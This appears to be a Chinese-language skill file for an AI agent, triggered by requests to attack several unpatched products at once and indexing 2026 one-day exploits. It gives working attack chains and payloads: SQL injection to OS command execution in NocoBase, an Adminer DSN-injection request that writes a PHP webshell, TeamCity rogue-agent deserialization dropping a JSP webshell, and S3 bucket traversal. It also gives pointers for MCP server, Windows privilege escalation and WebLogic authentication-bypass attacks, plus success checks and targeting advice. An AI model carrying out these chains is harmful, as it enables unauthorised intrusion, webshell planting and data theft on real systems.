---
name: 2026-multi-product-1day-pack
aliases: ["Adminer能直接连库吗", "这几个产品一起打", "Adminer那个单文件能进吗", "这几套产品一起扫一遍", "连着几个产品都没打补丁"]
description: "Use when 打 2026 多产品 1day：NocoBase/TeamCity/Adminer"
version: 1.0.0
tags: [nocobase, teamcity, hsqldb, linked-hash-map, agent-registration, agent-register, adminer, dsn-injection, seaweedfs, mcp, nhost, sglang, keras, pgcrypto, wer-alpc, byovd, node-tar, pypdf, vertex-ai, joomla, codeigniter, weblogic, saml, multi-product, 1day, sql-to-rce, deserialization, path-traversal, 52887, 63077, 56705, 54917, 0897, 2005, 20817, 23745, 24688, 2472, 27826, 34200, 3854, 41091, 48909, 60206, 63223]
---

# 2026 多产品 1day 包

33 个独立产品的 1day，来自 `XZ1r0/cve-2026-poc-collection` / `SecureWithUmer/CVE-2026-PoCs` / `zulloper` 三源。
落盘位置 `TGSEC-Qtzuu/domains/0day-exploits/github-enterprise/`（**目录名是批次名，不是产品族**），逐条台账 `PRODUCT-CVE-LEDGER.md`。

## 打法索引（按机制分节）

### A. SQLi → 堆叠语句 → OS 命令

**CVE-2026-52887 NocoBase ≤2.0.60（修 2.0.61）CVSS 10.0**

```
注入点:  filter[latestMsgReceiveTimestamp][$lt]
代码:    plugin-notification-in-app-message/src/server/defineMyInAppChannels.ts
         Sequelize.literal(`${sql} < ${filter.latestMsgReceiveTimestamp.$lt}`)   ← 无绑定
到 RCE:  pg driver 支持堆叠语句 → COPY (SELECT '') TO PROGRAM 'id'
前提:    vendor 默认 compose 把 nocobase 角色建成 superuser
认证:    默认 auth-basic allowSignUp:true → 匿名注册即达
指纹:    /api/app:getInfo 返回 name/version
判据:    时间盲注 pg_sleep(3) 3.0s±0.2 或直接 COPY 回显
PoC:     CVE-2026-52887/  (6 files, 实测 nocobase/nocobase:2.0.57)
```

同族：`CVE-2026-56705` Adminer、`CVE-2026-2005` PostgreSQL pgcrypto heap overflow、`CVE-2026-30655` esiclivre。

### B. DSN 注入 → 任意文件写 → RCE

**CVE-2026-56705 Adminer <5.4.3 CVSS 9.8**

```
根因:   adminer/drivers/mssql.inc.php attach() 不消毒 $server
        dsn("sqlsrv:Server=$host,...")   ← $server 里的分号被当 ODBC 属性分隔符
payload:
  auth[driver]   = mssql
  auth[server]   = 127.0.0.1;TraceFile=/var/www/shell.php;TraceOn=1
  auth[username] = <?php echo 'POC::'.shell_exec($_GET['c']);?>
  auth[password] = x
链:     ODBC unixODBC trace 在连接**失败前**就把 UID={...} 写进 TraceFile → webshell 落地
前置:   pdo_sqlsrv + Microsoft ODBC Driver for SQL Server
判据:   GET /shell.php?c=id 回 POC::uid=...
纪律:   一次未认证 login POST 就够，不要重复打（会重复覆盖文件）
PoC:    CVE-2026-56705/  (8 files)
```

### C. 反序列化 → 写 JSP webshell

**CVE-2026-63077 JetBrains TeamCity CVSS 9.8（在野利用）**

```
链:  1) POST /app/agents/v1/register  注册 rogue agent（自定 authToken）
     2) POST /app/agents/v1/commands/error  发 linked-hash-map XML
     3) HSQLDB 反序列化 → 写 JSP 到 ../webapps/ROOT
判据: 目标返回 agent id + 后续 GET /<name>.jsp?cmd=id 回显
CWE:  502
PoC:  CVE-2026-63077/  (2 files)
```

### D. 存储网关跨桶穿越

**CVE-2026-54917 SeaweedFS S3 gateway**

```
机制: S3 API 路径穿越 → 读任意 bucket 对象（绕过桶 ACL）
判据: 用 A 桶的 AK 读 B 桶对象成功；对照同 key 走正确桶返回 200
PoC:  CVE-2026-54917/  (9 files)
```

同族：`CVE-2026-23745` node-tar 任意文件覆盖、`CVE-2026-24688` pypdf 循环引用 DoS、`CVE-2026-27483` 路径穿越。

### E. AI / MCP 面

```
CVE-2026-27826  MCPwnfluence（Atlassian MCP）RCE — update-mcp-atlassian.sh
CVE-2026-34200  Nhost MCP Server
CVE-2026-2472   Vertex AI SDK (Google Cloud) XSS
CVE-2024-34359  SGLang 0.5.9 RCE
CVE-2026-3854   GHES scanner（真 GitHub Enterprise）
判据:  /mcp 或 /sse 端点可达 + tools/list 返回未授权工具集
```

### F. Windows 本地提权 / BYOVD

```
CVE-2026-20817  Windows Error Reporting ALPC LPE
CVE-2025-70795  STProcessMonitorBYOVD（带 .sln，需 VS 编译）
CVE-2026-41091  Microsoft Defender DoS
判据:  whoami /priv 看 SeImpersonate/SeDebug；驱动加载用 kdmapper 类工具
注意:  与 linux-privilege-escalation 正交，别混用
```

### G. 框架 / CMS 认证绕过

```
CVE-2026-60206  Oracle WebLogic SAML Auth Bypass
CVE-2026-63223  CodeIgniter 4 File Upload RCE
CVE-2026-48909  Joomla SP Exploit Tool
CVE-2026-0897   Google Keras HDF5 shape bomb DoS（模型加载面）
判据:  WebLogic 看 /console/login/LoginForm.jsp 版本；CI4 看 /index.php 与 upload 路由
```

## 通用判据纪律

1. **先指纹再打**：每条的版本区间来自 analysis.md，不要跨版本复用 payload。
2. **PoC 目录自带实测状态**：`analysis.md` 里的 `Status` 字段写明 CONFIRMED / theory，以其为准。
3. **不要信 `summary.md` 的 Product 字段**：那是落仓脚本写死的 `github-enterprise`，真产品在 `analysis.md` 标题与 Source 行。
4. 全量 33 条台账：`TGSEC-Qtzuu/domains/0day-exploits/PRODUCT-CVE-LEDGER.md`

## 关联

`1day-nuclei-kit`（模板扫描）、`vuln-report-reproduction`（报告复现）、`0day-exploit-library`（查洞）、`cve-precondition-triage`（前置核验）。
